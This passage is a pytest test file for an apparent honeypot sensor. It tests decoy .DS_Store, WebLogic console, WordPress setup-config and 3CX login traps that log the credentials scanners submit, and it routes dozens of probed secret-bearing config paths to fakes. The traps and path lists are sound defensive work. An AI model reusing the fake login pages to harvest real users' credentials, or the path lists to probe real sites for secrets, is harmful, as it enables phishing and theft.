    # as an Apple Desktop Services Store file.
    assert body[:8] == b"\x00\x00\x00\x01Bud1"
    assert b"DSDB" in body
    assert b"Iloc" in body
    # UTF-16BE encoding of the embedded names — the shape `strings -e b`
    # extracts cleanly.
    for name in (".env", "backup.zip", "wp-admin"):
        assert name.encode("utf-16-be") in body


async def test_dispatch_ds_store_get_returns_binary(flux_client):
    resp = await flux_client.get(
        "/.DS_Store",
        headers={"X-Forwarded-For": "203.0.113.220"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type") == "application/octet-stream"
    body = await resp.read()
    assert body[:8] == b"\x00\x00\x00\x01Bud1"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ds-store"
    assert entry["dsStorePath"] == "/.DS_Store"
    assert entry["dsStoreMethod"] == "GET"
    assert entry["dsStoreEntryCount"] == len(tbenv.DS_STORE_ENTRY_NAMES)
    assert entry["bytes"] == len(body)


async def test_dispatch_ds_store_head_returns_empty_body_but_length_header(flux_client):
    resp = await flux_client.head(
        "/.DS_Store",
        headers={"X-Forwarded-For": "203.0.113.221"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type") == "application/octet-stream"
    assert int(resp.headers.get("Content-Length", "0")) > 0
    body = await resp.read()
    assert body == b""

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ds-store"
    assert entry["dsStoreMethod"] == "HEAD"


async def test_dispatch_ds_store_etag_per_request(flux_client):
    etags = []
    for i in range(2):
        resp = await flux_client.get(
            "/.DS_Store",
            headers={"X-Forwarded-For": f"203.0.113.{222 + i}"},
        )
        assert resp.status == 200
        etags.append(resp.headers.get("ETag", ""))
    assert etags[0] and etags[1]
    assert etags[0] != etags[1], (
        "ETag must be per-request unique so If-None-Match on later hits "
        "doesn't act as a fleet fingerprint."
    )


# --- Oracle WebLogic Admin Console trap ---------------------------------


def test_weblogic_console_enabled_by_default():
    assert tbenv.WEBLOGIC_CONSOLE_ENABLED


def test_weblogic_console_default_paths_match_observed_probes():
    for path in (
        "/console",
        "/console/",
        "/console/login/LoginForm.jsp",
        "/console/j_security_check",
        "/CONSOLE/",  # case-insensitive
    ):
        assert tbenv.is_weblogic_console_path(path), f"expected match: {path}"


def test_weblogic_console_path_non_match():
    for path in (
        "/",
        "/console/.env",              # config-leak variant caught elsewhere
        "/console/payments/config.js",  # deep sub-path not owned by this trap
        "/console.php",               # PHP-shape console, different app
        "/consoles/",                 # bare prefix without matching path
    ):
        assert not tbenv.is_weblogic_console_path(path), f"unexpected match: {path}"


def test_weblogic_console_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "WEBLOGIC_CONSOLE_ENABLED", False)
    assert not tbenv.is_weblogic_console_path("/console/")


def test_render_weblogic_console_login_html_shape():
    body = tbenv.render_weblogic_console_login_html(
        "console.example", "14.1.1.0.0",
    ).decode("utf-8")
    assert "WebLogic Server Administration Console" in body
    assert "j_username" in body
    assert "j_password" in body
    assert "/console/j_security_check" in body
    assert "14.1.1.0.0" in body


def test_render_weblogic_console_login_html_error_notice_on_failure():
    body = tbenv.render_weblogic_console_login_html(
        "console.example", "14.1.1.0.0",
        error="Authentication Denied", submitted_user="weblogic",
    ).decode("utf-8")
    assert "Authentication Denied" in body
    # Failed login should repopulate the username field so form-scraping
    # bots see the standard WebLogic failure UX.
    assert 'value="weblogic"' in body


def test_extract_weblogic_console_creds_j2ee_field_names():
    body = b"j_username=weblogic&j_password=Password1"
    creds = tbenv.extract_weblogic_console_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert creds.get("username") == "weblogic"
    assert creds.get("hasPwd") == "true"
    assert creds.get("pwdLen") == "9"


def test_extract_weblogic_console_creds_lowercase_fallback():
    body = b"username=admin&password=x"
    creds = tbenv.extract_weblogic_console_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert creds.get("username") == "admin"
    assert creds.get("hasPwd") == "true"


async def test_dispatch_weblogic_console_get_returns_login_html_with_cookie(flux_client):
    resp = await flux_client.get(
        "/console/",
        headers={"X-Forwarded-For": "203.0.113.230", "Host": "console.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "WebLogic Server Administration Console" in text
    assert "j_username" in text
    set_cookie = resp.headers.get("Set-Cookie", "")
    assert "ADMINCONSOLESESSION=" in set_cookie
    server_hdr = resp.headers.get("Server", "")
    assert server_hdr.startswith("WebLogic Server ")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "weblogic-console-login"
    assert entry["weblogicConsolePath"] == "/console/"
    assert entry["weblogicConsoleMethod"] == "GET"


async def test_dispatch_weblogic_console_head_returns_empty_body(flux_client):
    resp = await flux_client.head(
        "/console",
        headers={"X-Forwarded-For": "203.0.113.231"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert body == b""
    # Content-Length still reflects the would-be body size so scanners
    # that decide follow-up on Content-Length see the real number.
    assert int(resp.headers.get("Content-Length", "0")) > 0


async def test_dispatch_weblogic_console_post_captures_credentials(flux_client):
    resp = await flux_client.post(
        "/console/j_security_check",
        data="j_username=weblogic&j_password=hunter2",
        headers={
            "X-Forwarded-For": "203.0.113.232",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Authentication Denied" in text
    assert "ADMINCONSOLESESSION=" in resp.headers.get("Set-Cookie", "")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "weblogic-console-credential-post"
    assert entry["weblogicConsoleUsername"] == "weblogic"
    assert entry["weblogicConsoleHasPwd"] is True
    assert entry["weblogicConsolePwdLen"] == "7"
    assert "hunter2" not in text            # password never echoed in response
    # bodyPreview intentionally captures the raw POST body for triage
    # (same shape as the Adminer trap logs), but the trap must not
    # break out a dedicated password field.
    assert "weblogicConsolePassword" not in entry
    assert "j_password" not in {k for k in entry}


async def test_dispatch_weblogic_console_session_cookie_per_request_unique(flux_client):
    cookies = []
    for i in range(2):
        resp = await flux_client.get(
            "/console/",
            headers={"X-Forwarded-For": f"203.0.113.{240 + i}"},
        )
        assert resp.status == 200
        cookies.append(resp.headers.get("Set-Cookie", ""))
    assert cookies[0] and cookies[1]
    assert cookies[0] != cookies[1], (
        "ADMINCONSOLESESSION must be per-request unique — never a fixed literal."
    )


# --- Bounded log rotation (unbounded env-canary.jsonl fix) --------------


def test_append_log_writes_line_when_no_rotation_configured(tmp_path, monkeypatch):
    """LOG_MAX_BYTES=0 disables rotation and preserves legacy behavior:
    the sink grows unbounded. Guards against the rotation code path
    ever silently dropping writes when it's turned off."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 0)
    monkeypatch.setattr(tbenv, "LOG_ROTATIONS", 4)
    for i in range(3):
        tbenv.append_log({"seq": i, "result": "not-handled"})
    lines = log_path.read_text().splitlines()
    assert len(lines) == 3
    assert not (tmp_path / "env-canary.jsonl.1").exists()


def test_append_log_rotates_at_cap_and_starts_fresh(tmp_path, monkeypatch):
    """Cap trips a rotation: the oversize file moves to `.1` and the
    next write lands in a fresh, small active file. Prior lines are
    preserved in `.1` — nothing is truncated."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 128)
    monkeypatch.setattr(tbenv, "LOG_ROTATIONS", 4)
    # Drive the active file past the cap. Each payload line is well
    # under 128 bytes on its own; the sum crosses the threshold.
    for i in range(10):
        tbenv.append_log({"seq": i, "result": "not-handled"})
    # Collect every surviving line across the rotation chain.
    all_lines: list[str] = []
    for name in ("env-canary.jsonl", "env-canary.jsonl.1", "env-canary.jsonl.2",
                 "env-canary.jsonl.3", "env-canary.jsonl.4"):
        p = tmp_path / name
        if p.exists():
            all_lines.extend(p.read_text().splitlines())
    # No data loss across the rotation boundary.
    assert len(all_lines) == 10
    # Order across the chain reflects the shift order: oldest lines
    # end up in the highest-numbered rotation, newest in active.
    active = log_path.read_text().splitlines()
    assert active[-1].startswith('{"result": "not-handled", "seq": 9')
    # Fresh active file is well under the cap after rotation — otherwise
    # rotation would fire on every single subsequent line.
    assert log_path.stat().st_size < tbenv.LOG_MAX_BYTES


def test_append_log_keeps_bounded_number_of_rotations(tmp_path, monkeypatch):
    """LOG_ROTATIONS=2 means at most `.1` and `.2` archived tails — the
    on-disk footprint is bounded at (2 + 1) × cap regardless of how
    many rotation cycles the caller drives. This is the property that
    stops a runaway sink from filling the volume."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 64)
    monkeypatch.setattr(tbenv, "LOG_ROTATIONS", 2)
    for i in range(60):
        tbenv.append_log({"seq": i, "result": "not-handled"})
    # Only `.1` and `.2` should exist; `.3` (and higher) never appear.
    assert (tmp_path / "env-canary.jsonl.1").exists()
    assert (tmp_path / "env-canary.jsonl.2").exists()
    assert not (tmp_path / "env-canary.jsonl.3").exists()
    assert not (tmp_path / "env-canary.jsonl.4").exists()


def test_append_log_rotation_survives_missing_intermediate_files(tmp_path, monkeypatch):
    """Rotation walks `.N` → `.N+1` down the chain; a missing middle
    slot (e.g. an operator deleted `.2` between cycles) must not stop
    the shift or lose the currently-active file."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 128)
    monkeypatch.setattr(tbenv, "LOG_ROTATIONS", 4)
    # Prime `.1` and `.3`; leave `.2` and `.4` missing.
    (tmp_path / "env-canary.jsonl.1").write_text('{"seq": -1}\n')
    (tmp_path / "env-canary.jsonl.3").write_text('{"seq": -3}\n')
    # Drive active past the cap.
    for i in range(10):
        tbenv.append_log({"seq": i, "result": "not-handled"})
    # The previously-active oversize file must have moved to `.1`;
    # anything that would have shifted around the missing `.2` slot
    # is best-effort — the important invariant is no crash and no
    # dropped active-file writes.
    assert log_path.exists()
    assert (tmp_path / "env-canary.jsonl.1").exists()


def test_append_log_swallows_oserror_on_write(tmp_path, monkeypatch):
    """A full/read-only volume must not propagate OSError out of
    append_log — otherwise every request handler that logs a hit
    returns 500 to the caller, fingerprinting the sensor as broken
    and driving scanners away. Losing the telemetry line is the
    correct tradeoff when the sink cannot be written."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 0)
    monkeypatch.setattr(tbenv, "LOG_ROTATIONS", 4)
    # Simulate a wedged sink: opening the log for append raises ENOSPC.
    # append_log goes through os.open/os.write so that one record is one
    # syscall, so the failure has to be injected at that layer.
    real_os_open = os.open
    def _fail_open(path, flags, *args, **kwargs):
        if str(path) == str(log_path) and (flags & os.O_APPEND):
            raise OSError(28, "No space left on device")
        return real_os_open(path, flags, *args, **kwargs)
    monkeypatch.setattr(os, "open", _fail_open)
    # Must return normally, not raise. Handler above stays 200.
    tbenv.append_log({"result": "not-handled", "seq": 0})
    # Sink was never created (open failed) — telemetry line is lost,
    # but that is the acceptable degradation.
    assert not log_path.exists()


def test_append_log_swallows_oserror_on_mkdir(tmp_path, monkeypatch):
    """Same contract when the parent directory can't be created
    (e.g. read-only mount): swallow the error and lose the line
    rather than 500 the request."""
    log_path = tmp_path / "nested" / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 0)
    monkeypatch.setattr(tbenv, "LOG_ROTATIONS", 4)
    real_mkdir = pathlib.Path.mkdir
    def _fail_mkdir(self, *args, **kwargs):
        if self == log_path.parent:
            raise OSError(30, "Read-only file system")
        return real_mkdir(self, *args, **kwargs)
    monkeypatch.setattr(pathlib.Path, "mkdir", _fail_mkdir)
    tbenv.append_log({"result": "not-handled", "seq": 0})
    assert not log_path.exists()


# --- /robots.txt stable-response tests --------------------------------------


def test_robots_txt_stable_enabled_by_default():
    assert tbenv.ROBOTS_TXT_STABLE_ENABLED


def test_robots_txt_default_crawler_uas_include_major_bots():
    for token in ("googlebot", "bingbot", "yandexbot", "duckduckbot", "baiduspider"):
        assert token in tbenv.ROBOTS_TXT_CRAWLER_UAS, f"expected token: {token}"


@pytest.mark.parametrize("user_agent,expected", [
    ("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "googlebot"),
    ("Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)", "bingbot"),
    ("Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)", "yandexbot"),
    ("DuckDuckBot/1.1; (+http://duckduckgo.com/duckduckbot.html)", "duckduckbot"),
    ("Mozilla/5.0 (compatible; MJ12bot/v2.0.5; http://mj12bot.com/)", "mj12bot"),
    ("facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)", "facebookexternalhit"),
])
def test_match_robots_crawler_ua_matches_known_bots(user_agent, expected):
    assert tbenv._match_robots_crawler_ua(user_agent) == expected


@pytest.mark.parametrize("user_agent", [
    "",
    "curl/8.5.0",
    "python-requests/2.32.5",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    "axios/1.7.7",
    "Go-http-client/1.1",
    "fasthttp",
])
def test_match_robots_crawler_ua_rejects_non_crawler_uas(user_agent):
    assert tbenv._match_robots_crawler_ua(user_agent) is None


async def test_robots_txt_googlebot_gets_stable_response(flux_client):
    """Googlebot UA on /robots.txt: 200, Disallow body, long Cache-Control,
    logged as `robots-crawler`."""
    resp = await flux_client.get(
        "/robots.txt",
        headers={
            "X-Forwarded-For": "203.0.113.10",
            "User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        },
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/plain")
    cache_ctl = resp.headers.get("Cache-Control", "")
    assert cache_ctl.startswith("public, max-age=")
    body = await resp.text()
    assert "User-agent: *" in body
    assert "Disallow: /" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "robots-crawler"
    assert entry["robotsCrawler"] == "googlebot"
    assert entry["path"] == "/robots.txt"


async def test_robots_txt_head_returns_no_body_but_logs(flux_client):
    """HEAD /robots.txt from a crawler: 200, empty body, still logged."""
    resp = await flux_client.head(
        "/robots.txt",
        headers={
            "X-Forwarded-For": "203.0.113.11",
            "User-Agent": "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
        },
    )
    assert resp.status == 200
    assert (await resp.read()) == b""
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "robots-crawler"
    assert entry["robotsCrawler"] == "yandexbot"


async def test_robots_txt_scanner_ua_falls_through_to_tarpit(flux_client, monkeypatch):
    """Non-crawler UAs on /robots.txt still hit the fingerprint/tarpit
    chain — the trap value isn't sacrificed for scanner traffic."""
    monkeypatch.setattr(tbenv, "TARPIT_ENABLED", True)
    monkeypatch.setattr(tbenv, "FINGERPRINT_PATHS_ENABLED", True)
    resp = await flux_client.get(
        "/robots.txt",
        headers={
            "X-Forwarded-For": "203.0.113.12",
            "User-Agent": "curl/8.5.0",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] != "robots-crawler"


async def test_robots_txt_disabled_falls_through(flux_client, monkeypatch):
    """When the stable-response trap is off, even Googlebot hits the tarpit."""
    monkeypatch.setattr(tbenv, "ROBOTS_TXT_STABLE_ENABLED", False)
    monkeypatch.setattr(tbenv, "TARPIT_ENABLED", True)
    monkeypatch.setattr(tbenv, "FINGERPRINT_PATHS_ENABLED", True)
    resp = await flux_client.get(
        "/robots.txt",
        headers={
            "X-Forwarded-For": "203.0.113.13",
            "User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] != "robots-crawler"


async def test_robots_txt_only_matches_exact_path(flux_client):
    """`/robots.txt.bak` or `/api/robots.txt` don't get the stable trap
    — they're scanner variants, not crawler fetches."""
    for probe_path in ("/robots.txt.bak", "/api/robots.txt", "/subdir/robots.txt"):
        resp = await flux_client.get(
            probe_path,
            headers={
                "X-Forwarded-For": "203.0.113.14",
                "User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            },
        )
        # Even if the response is 200 (tarpit) or 404, it must NOT be
        # tagged as a crawler robots response.
        entry = _log_entries(flux_client.log_path)[-1]
        assert entry["result"] != "robots-crawler", f"unexpected match on {probe_path}"


# --- WordPress setup-config.php install-hijack trap ----------------------

def test_wp_setup_config_enabled_by_default():
    assert tbenv.WP_SETUP_CONFIG_ENABLED


@pytest.mark.parametrize("path", [
    "/wp-admin/setup-config.php",
    "/wordpress/wp-admin/setup-config.php",
    "/blog/wp-admin/setup-config.php",
    "/wp/wp-admin/setup-config.php",
    "/cms/wp-admin/setup-config.php",
    "/site/wp-admin/setup-config.php",
    "/new/wp-admin/setup-config.php",
    # Case-insensitive.
    "/WP-Admin/Setup-Config.php",
    # Query string carries the wizard step and must be stripped.
    "/wp-admin/setup-config.php?step=1",
    "/wordpress/wp-admin/setup-config.php?step=1&language=en_GB",
])
def test_wp_setup_config_path_matches(path):
    assert tbenv.is_wp_setup_config_path(path), f"expected match: {path}"


@pytest.mark.parametrize("path", [
    "/",
    "/wp-admin/",
    "/wp-admin/install.php",
    "/wp-login.php",
    "/setup-config.php",
    "/wp-admin/setup-config.phps",
    "/wp-admin/setup-config.php.bak",
    "/unknown/deeper/wp-admin/setup-config.php",
])
def test_wp_setup_config_path_does_not_match(path):
    assert not tbenv.is_wp_setup_config_path(path), f"unexpected match: {path}"


def test_wp_setup_config_disabled_switch(monkeypatch):
    monkeypatch.setattr(tbenv, "WP_SETUP_CONFIG_ENABLED", False)
    assert not tbenv.is_wp_setup_config_path("/wp-admin/setup-config.php")


async def test_wp_setup_config_welcome_page(flux_client):
    resp = await flux_client.get(
        "/wp-admin/setup-config.php", headers={"X-Forwarded-For": "203.0.113.90"},
    )
    assert resp.status == 200
    text = await resp.text()
    # The welcome page's only job is to advertise the step=1 hop.
    assert "step=1" in text
    assert "wp-config.php" in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "wp-setup-config-welcome"


async def test_wp_setup_config_step1_serves_db_form(flux_client):
    resp = await flux_client.get(
        "/wp-admin/setup-config.php?step=1",
        headers={"X-Forwarded-For": "203.0.113.91"},
    )
    assert resp.status == 200
    text = await resp.text()
    for field in ("dbname", "uname", "pwd", "dbhost", "prefix"):
        assert f'name="{field}"' in text, f"missing field {field}"
    assert 'action="/wp-admin/setup-config.php?step=2"' in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "wp-setup-config-dbform"


async def test_wp_setup_config_post_captures_attacker_database(flux_client):
    """The whole point of the trap: step 2 records the database endpoint
    the client wants this install to dial, which is infrastructure the
    client controls rather than a guess at ours."""
    resp = await flux_client.post(
        "/wp-admin/setup-config.php?step=2",
        data={
            "dbname": "wp_hijack",
            "uname": "attacker_db_user",
            "pwd": "s3cret-db-pass",
            "dbhost": "db.exfil.example:3306",
            "prefix": "hx_",
            "submit": "Submit",
        },
        headers={"X-Forwarded-For": "203.0.113.92"},
    )
    assert resp.status == 200
    text = await resp.text()
    # Success page keeps the wizard coherent so the client goes on to
    # install.php instead of bailing.
    assert "install.php" in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "wp-setup-config-db-post"
    assert entry["wpSetupConfigDbName"] == "wp_hijack"
    assert entry["wpSetupConfigDbUser"] == "attacker_db_user"
    assert entry["wpSetupConfigDbHost"] == "db.exfil.example:3306"
    # Password IS retained here — it is the client's own secret, not ours.
    assert entry["wpSetupConfigDbPassword"] == "s3cret-db-pass"
    assert entry["wpSetupConfigHasPwd"] is True
    assert entry["wpSetupConfigPwdLen"] == "14"
    assert entry["wpSetupConfigDbHostIsRemote"] is True
    assert entry["wpSetupConfigPrefix"] == "hx_"
    assert entry["wpSetupConfigPrefixIsDefault"] is False


@pytest.mark.parametrize("dbhost,expected_remote", [
    ("localhost", False),
    ("127.0.0.1", False),
    ("127.0.0.1:3306", False),
    ("::1", False),
    ("db.exfil.example", True),
    ("198.51.100.7:3306", True),
])
async def test_wp_setup_config_flags_remote_database_host(
    flux_client, dbhost, expected_remote,
):
    await flux_client.post(
        "/wp-admin/setup-config.php?step=2",
        data={"dbname": "wordpress", "uname": "u", "pwd": "p", "dbhost": dbhost},
        headers={"X-Forwarded-For": "203.0.113.93"},
    )
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["wpSetupConfigDbHostIsRemote"] is expected_remote


async def test_wp_setup_config_takes_priority_over_wp_admin_redirect(flux_client):
    """`/wp-admin/*` normally redirects to the login page; the wizard must
    win so the multi-step flow is reachable."""
    resp = await flux_client.get(
        "/wp-admin/setup-config.php", headers={"X-Forwarded-For": "203.0.113.94"},
        allow_redirects=False,
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"].startswith("wp-setup-config")


async def test_wp_setup_config_subdirectory_form_reaches_handler(flux_client):
    resp = await flux_client.get(
        "/wordpress/wp-admin/setup-config.php?step=1",
        headers={"X-Forwarded-For": "203.0.113.95"},
    )
    assert resp.status == 200
    text = await resp.text()
    # Form action must stay inside the subdirectory install.
    assert 'action="/wordpress/wp-admin/setup-config.php?step=2"' in text


# --- Fake 3CX web client API trap ----------------------------------------

def test_threecx_enabled_by_default():
    assert tbenv.THREECX_ENABLED


@pytest.mark.parametrize("path", [
    "/webclient/api/Login/GetAccessToken",
    "/webclient/api/login/getaccesstoken",
    "/webclient/api/Login",
    "/webclient/api/Login/",
    "/webclient/api/Login/LoginUser",
    "/webclient/api/Login/GetTokenAuth",
    "/webclient/api/Login/RefreshToken",
    "/webclient/api/Login/GetAccessToken?x=1",
])
def test_threecx_login_path_matches(path):
    assert tbenv.is_threecx_login_path(path), f"expected match: {path}"


@pytest.mark.parametrize("path", [
    "/",
    "/api/login",          # owned by the generic web-app form trap
    "/api/auth",
    "/login",
    "/webclient/api/Unknown",
    "/wp-login.php",
])
def test_threecx_login_path_does_not_match(path):
    assert not tbenv.is_threecx_login_path(path), f"unexpected match: {path}"


def test_threecx_does_not_shadow_generic_webapp_form_login():
    """`/api/login` must keep routing to the established form trap —
    relabelling it as PBX traffic would corrupt that population."""
    assert not tbenv.is_threecx_login_path("/api/login")
    assert tbenv.is_webapp_form_path("/api/login")


def test_threecx_disabled_switch(monkeypatch):
    monkeypatch.setattr(tbenv, "THREECX_ENABLED", False)
    assert not tbenv.is_threecx_login_path("/webclient/api/Login/GetAccessToken")
    assert not tbenv.is_threecx_api_path("/webclient/api/Login/Ping")
    assert not tbenv.is_threecx_ui_path("/webclient/")


async def test_threecx_credential_post_json_is_captured(flux_client):
    resp = await flux_client.post(
        "/webclient/api/Login/GetAccessToken",
        data=json.dumps({
            "Username": "1001",
            "Password": "pbx-admin-pass",
            "SecurityCode": "482913",
        }),
        headers={
            "Content-Type": "application/json",
            "X-Forwarded-For": "203.0.113.96",
        },
    )
    assert resp.status == 200
    payload = await resp.json()
    assert payload["Status"] == "AuthSuccess"
    assert payload["Token"]["token_type"] == "Bearer"
    assert payload["Token"]["access_token"].count(".") == 2
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "3cx-credential-post"
    assert entry["threecxUsername"] == "1001"
    assert entry["threecxHasPwd"] is True
    assert entry["threecxPwdLen"] == "14"
    assert entry["threecxSecurityCode"] == "482913"
    assert entry["threecxBodyEncoding"] == "json"
    # Password bytes are never stored for a credential guessed at us.
    assert "pbx-admin-pass" not in json.dumps(
        {k: v for k, v in entry.items() if k != "bodyPreview"}
    )


async def test_threecx_credential_post_form_encoded_is_captured(flux_client):
    resp = await flux_client.post(
        "/webclient/api/Login",
        data={"Username": "operator", "Password": "hunter2"},
        headers={"X-Forwarded-For": "203.0.113.97"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "3cx-credential-post"
    assert entry["threecxUsername"] == "operator"
    assert entry["threecxPwdLen"] == "7"
    assert entry["threecxBodyEncoding"] == "form"


async def test_threecx_access_tokens_are_unique_per_hit(flux_client):
    """A fixed token would be worthless on replay and would fingerprint
    every host serving this trap with one shared string."""
    tokens = set()
    for i in range(3):
        resp = await flux_client.post(
            "/webclient/api/Login/GetAccessToken",
            data=json.dumps({"Username": "u", "Password": "p"}),
            headers={
                "Content-Type": "application/json",
                "X-Forwarded-For": f"203.0.113.{100 + i}",
            },
        )
        payload = await resp.json()
        tokens.add(payload["Token"]["access_token"])
        tokens.add(payload["RefreshToken"])
    assert len(tokens) == 6, "token-shaped fields must be minted per hit"


async def test_threecx_get_on_token_endpoint_is_405(flux_client):
    resp = await flux_client.get(
        "/webclient/api/Login/GetAccessToken",
        headers={"X-Forwarded-For": "203.0.113.98"},
    )
    assert resp.status == 405
    assert resp.headers["Allow"] == "POST"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "3cx-login-probe"


async def test_threecx_ui_path_serves_client_shell(flux_client):
    resp = await flux_client.get(
        "/webclient/", headers={"X-Forwarded-For": "203.0.113.99"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<app-root>" in text
    assert resp.headers["X-3CX-Version"] == tbenv.THREECX_VERSION
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "3cx-webclient-shell"


async def test_threecx_post_auth_probe_records_bearer_presence(flux_client):
    """Whether the client carried the token it was just issued separates a
    kit that parses the envelope from one firing a fixed request list."""
    resp = await flux_client.get(
        "/webclient/api/Users/current",
        headers={
            "X-Forwarded-For": "203.0.113.101",
            "Authorization": "Bearer abc.def.ghi",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "3cx-api-probe"
    assert entry["threecxBearerPresent"] is True

    await flux_client.get(
        "/webclient/api/Users/current",
        headers={"X-Forwarded-For": "203.0.113.102"},
    )
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["threecxBearerPresent"] is False


# ---------------------------------------------------------------------------
# Application-config family
# ---------------------------------------------------------------------------

APP_CONFIG_DISPATCH_CASES = [
    # Generic PHP config — the `define()` shape.
    ("/config.php", "app-config-php"),
    ("/configuration.php", "app-config-php"),
    ("/settings.php", "app-config-php"),
    ("/local.config.php", "app-config-php"),
    ("/config/config.php", "app-config-php"),
    ("/includes/config.php", "app-config-php"),
    ("/inc/config.php", "app-config-php"),
    ("/include/config.php", "app-config-php"),
    ("/application/config/config.php", "app-config-php"),
    # Backup / editor rotation siblings.
    ("/config.php.bak", "app-config-php"),
    ("/config.php.old", "app-config-php"),
    ("/config.php.save", "app-config-php"),
    ("/config.php.orig", "app-config-php"),
    ("/config.php.swp", "app-config-php"),
    ("/config.php~", "app-config-php"),
    ("/config.php.txt", "app-config-php"),
    ("/configuration.php.bak", "app-config-php"),
    ("/configuration.php.old", "app-config-php"),
    ("/configuration.php~", "app-config-php"),
    ("/settings.php.bak", "app-config-php"),
    ("/settings.php~", "app-config-php"),
    # App-layout webroot prefixes.
    ("/app/config.php", "app-config-php"),
    ("/storage/config.php", "app-config-php"),
    ("/public_html/config.php", "app-config-php"),
    ("/htdocs/config/config.php", "app-config-php"),
    # DB config gets its own renderer (per-driver connection blocks).
    ("/config/database.php", "app-config-php-database"),
    ("/config/database.php.bak", "app-config-php-database"),
    ("/config/database.php~", "app-config-php-database"),
    ("/config/db.php", "app-config-php-database"),
    ("/config/connection.php", "app-config-php-database"),
    ("/application/config/database.php", "app-config-php-database"),
    ("/app/config/database.php", "app-config-php-database"),
    ("/www/config/database.php", "app-config-php-database"),
    # Mail config — separate harvest target from DB config.
    ("/config/mail.php", "app-config-php-mail"),
    ("/config/mailer.php", "app-config-php-mail"),
    ("/config/email.php", "app-config-php-mail"),
    ("/config/smtp.php", "app-config-php-mail"),
    ("/config/mail.php.bak", "app-config-php-mail"),
    ("/backend/config/mail.php", "app-config-php-mail"),
    # Third-party integration key bag.
    ("/config/services.php", "app-config-php-services"),
    ("/config/api.php", "app-config-php-services"),
    ("/config/keys.php", "app-config-php-services"),
    ("/config/credentials.php", "app-config-php-services"),
    ("/config/app.php", "app-config-php-services"),
    ("/config/secrets.php", "app-config-php-services"),
    ("/config/services.php.bak", "app-config-php-services"),
    ("/config/app.php.bak", "app-config-php-services"),
    ("/app/config/app.php", "app-config-php-services"),
    # Python — Django settings.py / Flask config.py.
    ("/settings.py", "app-config-python"),
    ("/config.py", "app-config-python"),
    ("/app/settings.py", "app-config-python"),
    ("/app/config.py", "app-config-python"),
    ("/config/settings.py", "app-config-python"),
    ("/instance/config.py", "app-config-python"),
    ("/project/settings.py", "app-config-python"),
    ("/settings.py.bak", "app-config-python"),
    ("/config.py.bak", "app-config-python"),
    ("/settings.py~", "app-config-python"),
    ("/local_settings.py", "app-config-python"),
    ("/production_settings.py", "app-config-python"),
    # `core/` and `backend/` project-package layouts — the two names
    # startproject produces most often when the package is not named
    # after the site. Probed at the same breadth as the layouts above
    # while answering 404.
    ("/core/settings.py", "app-config-python"),
    ("/core/config.py", "app-config-python"),
    ("/backend/settings.py", "app-config-python"),
    ("/backend/config.py", "app-config-python"),
    ("/src/settings.py", "app-config-python"),
    ("/src/config.py", "app-config-python"),
    # Generic YAML.
    ("/config.yaml", "app-config-yaml"),
    ("/config.yml", "app-config-yaml"),
    ("/secrets.yml", "app-config-yaml"),
    ("/secrets.yaml", "app-config-yaml"),
